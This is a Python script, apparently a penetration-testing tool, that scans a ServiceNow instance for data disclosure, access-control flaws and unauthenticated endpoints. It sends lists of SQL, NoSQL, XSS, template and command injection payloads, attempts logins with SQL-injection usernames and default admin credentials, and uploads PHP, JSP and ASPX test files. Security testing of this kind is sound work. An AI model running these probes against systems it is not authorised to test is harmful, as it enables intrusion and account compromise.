#!/usr/bin/env python3
"""
ServiceNow Security Assessment Tool
Comprehensive security testing for ServiceNow instances
"""

import requests
import json
import argparse
import sys
import time
import random
import re
from urllib.parse import urljoin, quote
from datetime import datetime
import xml.etree.ElementTree as ET

class ServiceNowSecurityAssessment:
    def __init__(self, base_url, username=None, password=None, session_token=None):
        """
        Initialize the security assessment tool
        
        Args:
            base_url (str): ServiceNow instance URL
            username (str): Username for authentication (optional)
            password (str): Password for authentication (optional)
            session_token (str): Session token for authentication (optional)
        """
        self.base_url = base_url.rstrip('/')
        self.session = requests.Session()
        self.vulnerabilities = []
        self.information_disclosures = []
        self.accessible_endpoints = []
        
        # Set up authentication if provided
        if username and password:
            self.session.auth = (username, password)
        elif session_token:
            self.session.headers.update({'Authorization': f'Bearer {session_token}'})
        
        # Common headers
        self.session.headers.update({
            'User-Agent': 'ServiceNow-Security-Assessment/1.0',
            'Accept': 'application/json',
            'Content-Type': 'application/json'
        })
        
        # Rate limiting
        self.request_delay = 1.0
        
    def log(self, message, level="INFO"):
        """Log messages with timestamp"""
        timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        print(f"[{timestamp}] [{level}] {message}")
    
    def make_request(self, endpoint, method="GET", params=None, data=None, headers=None):
        """Make a request with rate limiting and error handling"""
        try:
            # Rate limiting with jitter
            time.sleep(self.request_delay + random.uniform(0, 0.5))
            
            url = urljoin(self.base_url, endpoint)
            
            # Merge headers
            req_headers = self.session.headers.copy()
            if headers:
                req_headers.update(headers)
            
            response = self.session.request(
                method=method,
                url=url,
                params=params,
                json=data,
                headers=req_headers,
                timeout=15,
                allow_redirects=True
            )
            
            return response
            
        except requests.RequestException as e:
            self.log(f"Request failed for {endpoint}: {e}", "ERROR")
            return None
    
    def check_information_disclosure(self):
        """Check for information disclosure vulnerabilities"""
        self.log("Checking for information disclosure...")
        
        disclosure_tests = [
            # System information endpoints
            {
                'endpoint': '/api/now/table/sys_properties',
                'description': 'System properties disclosure',
                'severity': 'Medium',
                'risk_indicators': ['database', 'password', 'secret', 'token']
            },
            {
                'endpoint': '/api/now/table/sys_user',
                'description': 'User information disclosure',
                'severity': 'High',
                'risk_indicators': ['email', 'user_name', 'first_name']
            },
            {
                'endpoint': '/api/now/table/sys_user_role',
                'description': 'User roles disclosure',
                'severity': 'Medium',
                'risk_indicators': ['admin', 'role']
            },
            {
                'endpoint': '/api/now/table/sys_dictionary',
                'description': 'Database schema disclosure',
                'severity': 'Low',
                'risk_indicators': ['table', 'column', 'field']
            },
            {
                'endpoint': '/stats.do',
                'description': 'System statistics disclosure',
                'severity': 'Low',
                'risk_indicators': ['memory', 'cpu', 'database']
            },
            {
                'endpoint': '/cache.do',
                'description': 'Cache information disclosure',
                'severity': 'Low',
                'risk_indicators': ['cache', 'size', 'entries']
            },
            {
                'endpoint': '/xmlapi',
                'description': 'Legacy XML API access',
                'severity': 'Medium',
                'risk_indicators': ['xml', 'data']
            },
            # Engagement Center specific (from code analysis)
            {
                'endpoint': '/api/sn_csm_ec/engagement_center_api/checkUserRoles',
                'description': 'Engagement Center user roles',
                'severity': 'Medium',
                'risk_indicators': ['user', 'role', 'customer']
            }
        ]
        
        disclosures = []
        
        for test in disclosure_tests:
            response = self.make_request(test['endpoint'])
            
            if response:
                if response.status_code == 200:
                    # Analyze response content
                    content_analysis = self._analyze_response_content(response, test['risk_indicators'])
                    
                    disclosure = {
                        'endpoint': test['endpoint'],
                        'description': test['description'],
                        'severity': test['severity'],
                        'status_code': response.status_code,
                        'content_length': len(response.text),
                        'risk_indicators_found': content_analysis['indicators_found'],
                        'data_exposed': content_analysis['data_samples']
                    }
                    
                    disclosures.append(disclosure)
                    self.log(f"DISCLOSURE: {test['description']} - {test['endpoint']}", "WARNING")
                
                elif response.status_code in [401, 403]:
                    # Endpoint exists but requires authentication
                    self.accessible_endpoints.append({
                        'endpoint': test['endpoint'],
                        'status': 'Protected',
                        'status_code': response.status_code
                    })
        
        self.information_disclosures = disclosures
        return disclosures
    
    def _analyze_response_content(self, response, risk_indicators):
        """Analyze response content for sensitive information"""
        content = response.text.lower()
        indicators_found = []
        data_samples = []
        
        for indicator in risk_indicators:
            if indicator in content:
                indicators_found.append(indicator)
        
        # Try to parse as JSON for structured data analysis
        try:
            json_data = response.json()
            if isinstance(json_data, dict) and 'result' in json_data:
                results = json_data['result']
                if isinstance(results, list) and len(results) > 0:
                    # Sample first few records (redacted)
                    sample_count = min(3, len(results))
                    for i in range(sample_count):
                        sample = {}
                        for key, value in results[i].items():
                            if key in ['sys_id', 'name', 'user_name', 'email']:
                                sample[key] = str(value)[:20] + "..." if len(str(value)) > 20 else str(value)
                        data_samples.append(sample)
        except:
            # Not JSON or parsing failed
            pass
        
        return {
            'indicators_found': indicators_found,
            'data_samples': data_samples
        }
    
    def test_injection_vulnerabilities(self):
        """Test for injection vulnerabilities"""
        self.log("Testing for injection vulnerabilities...")
        
        # Test endpoints (use accessible ones first)
        test_endpoints = [
            '/api/now/table/incident',
            '/api/now/table/sys_user',
            '/api/sn_csm_ec/engagement_center_api/checkUserRoles'
        ]
        
        injection_payloads = {
            'sql_injection': [
                "' OR '1'='1",
                "' UNION SELECT 1,2,3,4,5--",
                "'; DROP TABLE test;--",
                "' OR 1=1--",
                "admin'--",
                "' OR 'x'='x"
            ],
            'nosql_injection': [
                "{'$ne': null}",
                "{'$gt': ''}",
                "[$ne]=null",
                "[$regex]=.*"
            ],
            'xss_injection': [
                "<script>alert('XSS')</script>",
                "javascript:alert(1)",
                "<img src=x onerror=alert(1)>",
                "'><script>alert(document.domain)</script>",
                "\"><script>alert(String.fromCharCode(88,83,83))</script>"
            ],
            'template_injection': [
                "${7*7}",
                "{{7*7}}",
                "#{7*7}",
                "<%= 7*7 %>",
                "${java.lang.Runtime.getRuntime().exec('id')}"
            ],
            'command_injection': [
                "; ls -la",
                "| whoami",
                "&& dir",
                "`id`",
                "$(whoami)"
            ]
        }
        
        vulnerable_params = []
        
        for endpoint in test_endpoints:
            for injection_type, payloads in injection_payloads.items():
                for payload in payloads:
                    # Test different parameters
                    test_params = [
                        {'sysparm_query': payload},
                        {'sysparm_fields': payload},
                        {'q': payload},
                        {'search': payload}
                    ]
                    
                    for params in test_params:
                        response = self.make_request(endpoint, params=params)
                        
                        if response:
                            vulnerability = self._analyze_injection_response(
                                response, endpoint, params, payload, injection_type
                            )
                            
                            if vulnerability:
                                vulnerable_params.append(vulnerability)
                                self.log(f"POTENTIAL {injection_type.upper()}: {endpoint} - {payload}", "WARNING")
        
        return vulnerable_params
    
    def _analyze_injection_response(self, response, endpoint, params, payload, injection_type):
        """Analyze response for injection vulnerability indicators"""
        # Error-based detection
        error_indicators = {
            'sql_injection': [
                'sql syntax', 'mysql', 'oracle', 'postgresql', 'sqlite',
                'invalid column', 'syntax error', 'near', 'unexpected token',
                'ora-', 'msg ', 'microsoft ole db'
            ],
            'nosql_injection': [
                'mongodb', 'invalid query', 'bson', 'json parse error'
            ],
            'xss_injection': [
                '<script', 'javascript:', 'onerror', 'onload'
            ],
            'template_injection': [
                'freemarker', 'velocity', 'thymeleaf', 'templateexception',
                'parse error', 'undefined variable'
            ],
            'command_injection': [
                'command not found', 'permission denied', 'no such file',
                'cannot execute', 'sh:', 'cmd.exe'
            ]
        }
        
        response_text = response.text.lower()
        status_code = response.status_code
        
        # Check for error indicators
        indicators_found = []
        for indicator in error_indicators.get(injection_type, []):
            if indicator in response_text:
                indicators_found.append(indicator)
        
        # Check for unusual status codes or response patterns
        suspicious_conditions = [
            status_code == 500,  # Internal server error
            status_code == 400 and 'error' in response_text,  # Bad request with error
            len(indicators_found) > 0,  # Error indicators found
            # XSS reflection check
            injection_type == 'xss_injection' and payload.lower() in response_text,
            # Template injection calculation check
            injection_type == 'template_injection' and '49' in response_text and '7*7' in payload
        ]
        
        if any(suspicious_conditions):
            return {
                'endpoint': endpoint,
                'parameters': params,
                'payload': payload,
                'injection_type': injection_type,
                'status_code': status_code,
                'indicators_found': indicators_found,
                'response_length': len(response.text),
                'severity': self._assess_injection_severity(injection_type, indicators_found)
            }
        
        return None
    
    def _assess_injection_severity(self, injection_type, indicators_found):
        """Assess severity of injection vulnerability"""
        if injection_type in ['sql_injection', 'command_injection']:
            return 'Critical'
        elif injection_type in ['template_injection', 'nosql_injection']:
            return 'High'
        elif injection_type == 'xss_injection':
            return 'Medium'
        else:
            return 'Low'
    
    def test_authentication_bypass(self):
        """Test for authentication bypass vulnerabilities"""
        self.log("Testing for authentication bypass...")
        
        bypass_tests = [
            # SQL injection in authentication
            {
                'username': "admin'--",
                'password': "anything",
                'description': 'SQL injection in username'
            },
            {
                'username': "' OR '1'='1'--",
                'password': "anything",
                'description': 'SQL injection bypass'
            },
            # Default credentials
            {
                'username': "admin",
                'password': "admin",
                'description': 'Default credentials'
            },
            {
                'username': "admin",
                'password': "",
                'description': 'Empty password'
            },
            # Common ServiceNow defaults
            {
                'username': "admin",
                'password': "admin",
                'description': 'ServiceNow default admin'
            }
        ]
        
        bypass_results = []
        
        for test in bypass_tests:
            # Test login endpoint
            login_data = {
                'user_name': test['username'],
                'user_password': test['password']
            }
            
            response = self.make_request(
                '/login.do',
                method='POST',
                data=login_data,
                headers={'Content-Type': 'application/x-www-form-urlencoded'}
            )
            
            if response:
                # Analyze response for successful authentication
                if self._is_authentication_successful(response):
                    bypass_results.append({
                        'test': test['description'],
                        'username': test['username'],
                        'password': test['password'],
                        'status_code': response.status_code,
                        'severity': 'Critical'
                    })
                    self.log(f"AUTH BYPASS: {test['description']}", "CRITICAL")
        
        return bypass_results
    
    def _is_authentication_successful(self, response):
        """Check if authentication was successful"""
        # Look for indicators of successful authentication
        success_indicators = [
            response.status_code == 302,  # Redirect after login
            'dashboard' in response.text.lower(),
            'welcome' in response.text.lower(),
            'logout' in response.text.lower(),
            'sysparm_ck' in response.cookies  # ServiceNow session token
        ]
        
        return any(success_indicators)
    
    def test_access_controls(self):
        """Test for broken access controls"""
        self.log("Testing access controls...")
        
        # Test direct object references
        test_records = [
            'admin',  # Common admin user
            '1',      # First record
            '2',      # Second record
            '00000000000000000000000000000000',  # Null GUID
            'ffffffffffffffffffffffffffffffff'   # Max GUID
        ]
        
        access_control_issues = []
        
        # Test user access
        for record_id in test_records:
            endpoint = f"/api/now/table/sys_user/{record_id}"
            response = self.make_request(endpoint)
            
            if response and response.status_code == 200:
                try:
                    user_data = response.json()
                    if 'result' in user_data:
                        access_control_issues.append({
                            'endpoint': endpoint,
                            'issue': 'Direct object reference',
                            'severity': 'High',
                            'description': f'Accessible user record: {record_id}',
                            'data_exposed': user_data['result']
                        })
                        self.log(f"ACCESS CONTROL: User record {record_id} accessible", "WARNING")
                except:
                    pass
        
        # Test enumeration
        enumeration_tests = [
            '/api/now/table/sys_user?sysparm_limit=100',
            '/api/now/table/incident?sysparm_limit=100',
            '/api/now/table/change_request?sysparm_limit=100'
        ]
        
        for endpoint in enumeration_tests:
            response = self.make_request(endpoint)
            
            if response and response.status_code == 200:
                try:
                    data = response.json()
                    if 'result' in data and len(data['result']) > 0:
                        access_control_issues.append({
                            'endpoint': endpoint,
                            'issue': 'Data enumeration',
                            'severity': 'Medium',
                            'description': f'Can enumerate {len(data["result"])} records',
                            'record_count': len(data['result'])
                        })
                        self.log(f"ENUMERATION: {len(data['result'])} records at {endpoint}", "WARNING")
                except:
                    pass
        
        return access_control_issues
    
    def test_file_upload_vulnerabilities(self):
        """Test for file upload vulnerabilities"""
        self.log("Testing file upload vulnerabilities...")
        
        upload_tests = [
            {
                'filename': 'test.php',
                'content': '<?php phpinfo(); ?>',
                'content_type': 'application/x-php'
            },
            {
                'filename': 'test.jsp',
                'content': '<% out.println("JSP executed"); %>',
                'content_type': 'application/x-jsp'
            },
            {
                'filename': 'test.aspx',
                'content': '<%@ Page Language="C#" %><% Response.Write("ASPX executed"); %>',
                'content_type': 'application/x-aspx'
            }
        ]
        
        upload_results = []
        
        # Common upload endpoints
        upload_endpoints = [
            '/api/now/attachment/file',
            '/api/now/attachment/upload'
        ]
        
        for endpoint in upload_endpoints:
            for test in upload_tests:
                files = {'file': (test['filename'], test['content'], test['content_type'])}
                
                try:
                    response = self.session.post(
                        urljoin(self.base_url, endpoint),
                        files=files,
                        timeout=15
                    )
                    
                    if response.status_code in [200, 201]:
                        upload_results.append({
                            'endpoint': endpoint,
                            'filename': test['filename'],
                            'status_code': response.status_code,
                            'severity': 'High',
                            'description': 'Malicious file upload allowed'
                        })
                        self.log(f"FILE UPLOAD: {test['filename']} uploaded to {endpoint}", "WARNING")
                        
                except Exception as e:
                    self.log(f"Upload test failed: {e}", "DEBUG")
        
        return upload_results
    
    def generate_security_report(self):
        """Generate comprehensive security assessment report"""
        report = {
            'target': self.base_url,
            'assessment_timestamp': datetime.now().isoformat(),
            'information_disclosures': self.information_disclosures,
            'injection_vulnerabilities': getattr(self, 'injection_vulnerabilities', []),
            'authentication_bypasses': getattr(self, 'auth_bypasses', []),
            'access_control_issues': getattr(self, 'access_issues', []),
            'file_upload_issues': getattr(self, 'upload_issues', []),
            'summary': {
                'total_vulnerabilities': len(self.vulnerabilities),
                'critical_issues': len([v for v in self.vulnerabilities if v.get('severity') == 'Critical']),
                'high_issues': len([v for v in self.vulnerabilities if v.get('severity') == 'High']),
                'medium_issues': len([v for v in self.vulnerabilities if v.get('severity') == 'Medium']),
                'low_issues': len([v for v in self.vulnerabilities if v.get('severity') == 'Low'])
            }
        }
        
        return report
    
    def run_full_assessment(self):
        """Run complete security assessment"""
        self.log(f"Starting security assessment for {self.base_url}")
        
        # Phase 1: Information Disclosure
        self.information_disclosures = self.check_information_disclosure()
        self.vulnerabilities.extend(self.information_disclosures)
        
        # Phase 2: Injection Testing
        self.injection_vulnerabilities = self.test_injection_vulnerabilities()
        self.vulnerabilities.extend(self.injection_vulnerabilities)
        
        # Phase 3: Authentication Testing
        self.auth_bypasses = self.test_authentication_bypass()
        self.vulnerabilities.extend(self.auth_bypasses)
        
        # Phase 4: Access Control Testing
        self.access_issues = self.test_access_controls()
        self.vulnerabilities.extend(self.access_issues)
        
        # Phase 5: File Upload Testing
        self.upload_issues = self.test_file_upload_vulnerabilities()
        self.vulnerabilities.extend(self.upload_issues)
        
        self.log("Security assessment complete!")
        
        return self.generate_security_report()

def main():
    parser = argparse.ArgumentParser(description='ServiceNow Security Assessment Tool')
    parser.add_argument('url', help='ServiceNow instance URL')
    parser.add_argument('-u', '--username', help='Username for authenticated testing')
    parser.add_argument('-p', '--password', help='Password for authenticated testing')
    parser.add_argument('-t', '--token', help='Session token for authenticated testing')
    parser.add_argument('-o', '--output', help='Output file for results (JSON)')
    parser.add_argument('--delay', type=float, default=1.0, help='Delay between requests (seconds)')
    parser.add_argument('--test-type', choices=['disclosure', 'injection', 'auth', 'access', 'upload', 'all'], 
                       default='all', help='Type of security tests to run')
    
    args = parser.parse_args()
    
    # Initialize assessment tool
    assessor = ServiceNowSecurityAssessment(
        base_url=args.url,
        username=args.username,
        password=args.password,
        session_token=args.token
    )
    
    assessor.request_delay = args.delay
    
    try:
        if args.test_type == 'all':
            report = assessor.run_full_assessment()
        else:
            # Run specific test type
            if args.test_type == 'disclosure':
                assessor.check_information_disclosure()
            elif args.test_type == 'injection':
                assessor.test_injection_vulnerabilities()
            elif args.test_type == 'auth':
                assessor.test_authentication_bypass()
            elif args.test_type == 'access':
                assessor.test_access_controls()
            elif args.test_type == 'upload':
                assessor.test_file_upload_vulnerabilities()
            
            report = assessor.generate_security_report()
        
        # Output results
        if args.output:
            with open(args.output, 'w') as f:
                json.dump(report, f, indent=2)
            print(f"\nSecurity assessment report saved to {args.output}")
        else:
            print("\n" + "="*60)
            print("SECURITY ASSESSMENT REPORT")
            print("="*60)
            print(json.dumps(report, indent=2))
        
        # Print summary
        summary = report['summary']
        print(f"\n{'='*40}")
        print("VULNERABILITY SUMMARY")
        print(f"{'='*40}")
        print(f"Total Vulnerabilities: {summary['total_vulnerabilities']}")
        print(f"Critical: {summary['critical_issues']}")
        print(f"High: {summary['high_issues']}")
        print(f"Medium: {summary['medium_issues']}")
        print(f"Low: {summary['low_issues']}")
        print(f"{'='*40}")
            
    except KeyboardInterrupt:
        print("\nAssessment interrupted by user")
        sys.exit(1)
    except Exception as e:
        print(f"Error during assessment: {e}")
        sys.exit(1)

if __name__ == "__main__":
    main()